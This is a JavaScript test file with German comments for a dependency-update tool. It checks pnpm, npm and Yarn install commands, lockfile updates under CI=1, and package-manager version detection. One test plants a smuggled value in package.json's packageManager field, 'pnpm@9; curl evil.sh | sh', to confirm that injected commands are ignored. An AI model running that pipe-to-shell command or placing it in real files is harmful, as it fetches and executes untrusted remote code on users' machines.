// Nach dem Anheben einer Version muss sich das Lockfile ändern dürfen, obwohl Lenzo
// Befehle mit CI=1 startet. Geprüft mit echtem pnpm an einem Monorepo mit veraltetem Lockfile.
import assert from "node:assert/strict";
import { execFileSync } from "node:child_process";
import { mkdtempSync, rmSync, writeFileSync } from "node:fs";
import os from "node:os";
import path from "node:path";
import { test } from "node:test";
import { ensurePackageManager, installCommand, installEnv, packageManagerSpec } from "../src/project.js";
import { run } from "../src/shell.js";

test("Installationsbefehle lassen Änderungen am Lockfile zu", () => {
  assert.equal(installCommand("pnpm"), "pnpm install --no-frozen-lockfile");
  assert.equal(installCommand("npm"), "npm install --no-audit --no-fund");
  assert.equal(installCommand("yarn"), "yarn install");
  assert.deepEqual(installEnv("yarn"), { YARN_ENABLE_IMMUTABLE_INSTALLS: "false" });
  assert.deepEqual(installEnv("pnpm"), {});
});

test("pnpm installiert mit CI=1 trotz veraltetem Lockfile, fehlt es, holt Lenzo es", async () => {
  const dir = mkdtempSync(path.join(os.tmpdir(), "relvo-pnpm-"));
  try {
    ensurePackageManager(dir, "pnpm");
    assert.ok((await run("pnpm --version", dir)).ok, "pnpm ist danach aufrufbar, auch für Kindprozesse");
    writeFileSync(path.join(dir, "package.json"), JSON.stringify({ name: "t", private: true, dependencies: { "is-number": "7.0.0" } }));
    const first = await run("pnpm install --lockfile-only", dir);
    assert.ok(first.ok, first.output);
    // Wie nach bumpDependency: package.json neuer als das Lockfile
    writeFileSync(path.join(dir, "package.json"), JSON.stringify({ name: "t", private: true, dependencies: { "is-number": "6.0.0" } }));

    const frozen = await run("pnpm install", dir);
    assert.equal(frozen.ok, false, "ohne Flag muss pnpm mit CI=1 ablehnen, sonst prüft dieser Test nichts");
    assert.match(frozen.output, /OUTDATED_LOCKFILE|frozen/i);

    const fixed = await run(installCommand("pnpm"), dir);
    assert.ok(fixed.ok, fixed.output);
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }
});

test("Version von pnpm und Yarn: Feld packageManager, sonst passend zum Lockfile", () => {
  const dir = mkdtempSync(path.join(os.tmpdir(), "relvo-pm-"));
  try {
    assert.equal(packageManagerSpec(dir, "pnpm"), "pnpm@9");
    writeFileSync(path.join(dir, "pnpm-lock.yaml"), "lockfileVersion: '6.0'\n");
    assert.equal(packageManagerSpec(dir, "pnpm"), "pnpm@8");
    writeFileSync(path.join(dir, "pnpm-lock.yaml"), "lockfileVersion: 5.4\n");
    assert.equal(packageManagerSpec(dir, "pnpm"), "pnpm@7");
    writeFileSync(path.join(dir, "package.json"), JSON.stringify({ packageManager: "pnpm@9.15.4+sha512.abc" }));
    assert.equal(packageManagerSpec(dir, "pnpm"), "pnpm@9.15.4");
    assert.equal(packageManagerSpec(dir, "yarn"), "yarn@1", "fremdes Feld zählt nicht");
    writeFileSync(path.join(dir, "package.json"), JSON.stringify({ packageManager: "pnpm@9; curl evil.sh | sh" }));
    assert.equal(packageManagerSpec(dir, "pnpm"), "pnpm@7", "eingeschleuste Befehle werden ignoriert");
    assert.equal(ensurePackageManager(dir, "npm"), null);
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }
});
